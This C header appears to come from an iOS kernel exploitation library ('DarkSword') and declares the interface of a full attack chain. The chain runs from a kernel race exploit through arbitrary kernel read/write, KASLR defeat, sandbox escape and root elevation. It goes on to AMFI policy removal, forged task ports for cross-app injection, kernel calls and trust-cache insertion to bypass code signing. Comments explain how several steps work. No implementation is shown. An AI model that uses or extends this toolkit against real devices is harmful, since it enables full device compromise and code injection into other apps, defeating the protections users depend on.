//
//  KXP.h — DarkSword kernel-primitive facade for the VantaHUD project
//
//  Bottom layer for: cross-app injection, global touch, code-sign bypass.
//  Runs the DarkSword (CVE-2025-24202-class) ICMP6_FILTER + IOSurface
//  physical-OOB race, corrupts a socket PCB, and publishes a stable
//  kernel read/write primitive plus the derived task/proc/port helpers.
//
//  Layer map:
//      kxp_bootstrap()            -> exploit runs once, kread/kwrite live
//      kxp_kbase()/kxp_kslide()   -> KASLR defeated (slide recovered)
//      kxp_kread/kwrite*          -> arbitrary kernel memory
//      kxp_escape_sandbox()       -> filesystem R/W outside container
//      kxp_elevate_root()         -> uid 0 via launchd ucred swap
//      kxp_amfi_allow_*()         -> per-cred AMFI policy dropped
//      kxp_task_port_for_pid()    -> forged task port (injection base)
//      kxp_proc_read/write()      -> cross-process memory
//      kxp_xpf_init()/kxp_kcall() -> kernelcache symbols + kernel call
//      kxp_trust_cache_add()      -> PPL trust-cache link (codesign bypass)
//

#ifndef KXP_H
#define KXP_H

#include <stdint.h>
#include <stdbool.h>
#include <stddef.h>
#include <mach/mach.h>

#ifdef __cplusplus
extern "C" {
#endif

/* ---- status ---- */
typedef enum {
    KXP_OK            = 0,
    KXP_ERR_OFFSETS   = -1,   /* offsets_init() unsupported build/device   */
    KXP_ERR_EXPLOIT   = -2,   /* race / IOSurface phase aborted            */
    KXP_ERR_KBASE     = -3,   /* kernel base not found / MH_MAGIC mismatch */
    KXP_ERR_PRIMITIVE = -4,   /* socket kread/kwrite not stable            */
    KXP_ERR_ARG       = -5,
    KXP_ERR_TASKPORT  = -6,   /* forged task port invalid                  */
    KXP_ERR_VMOP      = -7,   /* mach_vm_* failed on target                */
    KXP_ERR_NO_XPF    = -8,   /* kernelcache grab / XPF start failed       */
    KXP_ERR_KCALL     = -9,   /* kcall gadget unavailable / not enabled    */
} kxp_status;

const char *kxp_last_error(void);

/* Hook the vendored exploit calls on a hard failure. Aborts only the exploit
 * worker thread (pthread_exit), never the host app. */
void kxp_thread_abort(int code);

/* ---- phase 1: exploit + KASLR ---- */
int      kxp_bootstrap(void);          /* 0 on success; safe to call twice */
uint64_t kxp_kbase(void);              /* live kernel text base (slide applied) */
uint64_t kxp_kslide(void);             /* kbase - 0xfffffff007004000 */
uint64_t kxp_sym(uint64_t static_va);  /* static kernel VA -> live VA */

/* ---- phase 2: kernel memory ---- */
uint64_t kxp_kread64(uint64_t kaddr);
uint32_t kxp_kread32(uint64_t kaddr);
uint16_t kxp_kread16(uint64_t kaddr);
uint8_t  kxp_kread8(uint64_t kaddr);
uint64_t kxp_kread_ptr(uint64_t kaddr);         /* PAC-stripped */
void     kxp_kread(uint64_t kaddr, void *buf, size_t len);
void     kxp_kwrite64(uint64_t kaddr, uint64_t v);
void     kxp_kwrite32(uint64_t kaddr, uint32_t v);
void     kxp_kwrite16(uint64_t kaddr, uint16_t v);
void     kxp_kwrite8(uint64_t kaddr, uint8_t v);
void     kxp_kwrite(uint64_t kaddr, const void *buf, size_t len);

/* ---- phase 3: proc / task graph ---- */
uint64_t kxp_proc_self(void);
uint64_t kxp_task_self(void);
uint64_t kxp_proc_find(pid_t pid);
uint64_t kxp_proc_find_name(const char *name);
uint64_t kxp_proc_task(uint64_t proc);
uint64_t kxp_proc_ucred(uint64_t proc);         /* SMR-decoded, with scan fallback */
uint64_t kxp_proc_label(uint64_t proc);         /* ucred->cr_label */
pid_t    kxp_proc_pid(uint64_t proc);
const char *kxp_proc_name(uint64_t proc);       /* static buffer, not threadsafe */

/* ---- phase 4: task ports + cross-process memory ---- */
/* Forge a send right whose ip_kobject is the target proc's task. The result
 * passes every ipc check a real task_for_pid() port would, because the checks
 * happen at task_for_pid() time, not at port-use time. */
mach_port_t kxp_task_port_for_pid(pid_t pid);
/* Same splice, but aimed at proc_task(proc_find(0)). Convenience only: for
 * kernel memory prefer kread/kwrite, they do not depend on map semantics. */
mach_port_t kxp_kernel_task_port(void);

int kxp_proc_read(pid_t pid, uint64_t remote_va, void *buf, size_t len);
int kxp_proc_write(pid_t pid, uint64_t remote_va, const void *buf, size_t len);

/* ---- phase 5: privilege / policy ---- */
int kxp_escape_sandbox(void);          /* 0 = wrote outside container */
int kxp_elevate_root(void);            /* 0 = getuid()==0 */
int kxp_amfi_allow_self(void);         /* returns 1 if a slot was dropped */
int kxp_amfi_allow_pid(pid_t pid);
/* Zone-safe clear of a 0x20-byte MAC label policy slot. The generic
 * kxp_kwrite64() uses a 0x20-byte primitive that overflows a 32-byte
 * struct label when the slot is at +0x8/+0x10; this rewrites the whole
 * element with read-modify-write inside the zone boundary. */
void kxp_label_slot_clear(uint64_t label, uint32_t slot_off);

/* ---- phase 6: kernelcache symbols / kcall / codesign ---- */
int      kxp_xpf_init(void);           /* needs sandbox escape done first */
/* physmap translation probe: read-only XPF symbol dump. Fills g_* globals
 * used by the future kphys_write RO-zone writer. Returns 0 when the core
 * translation symbols resolved, -1 otherwise. Never writes kernel memory. */
int      kxp_translation_probe(void);
uint64_t kxp_xpf_cpu_ttep(void);
uint64_t kxp_xpf_gvirtbase(void);
uint64_t kxp_xpf_gphysbase(void);
uint64_t kxp_xpf_gphyssize(void);
uint64_t kxp_xpf_ptov_table(void);
uint64_t kxp_kcall_gadget(void);
int      kxp_kcall_available(void);    /* 1 only when built with KXP_KCALL_VERIFIED */
void     kxp_kcall_enable(int enable);
int      kxp_kcall(uint64_t fn,
                   uint64_t a0, uint64_t a1, uint64_t a2, uint64_t a3,
                   uint64_t a4, uint64_t a5, uint64_t a6, uint64_t a7,
                   uint64_t *ret);
/* Link one trust-cache entry. `mod_kaddr` must be a writable kernel scratch
 * buffer of >= 0x30 bytes (obtain one from your kernel allocator). Pass 0 to
 * have the call refuse with KXP_ERR_KCALL when no allocator is wired up. */
int kxp_trust_cache_add(const uint8_t cdhash[20], uint64_t mod_kaddr);

#ifdef __cplusplus
}
#endif

#endif /* KXP_H */
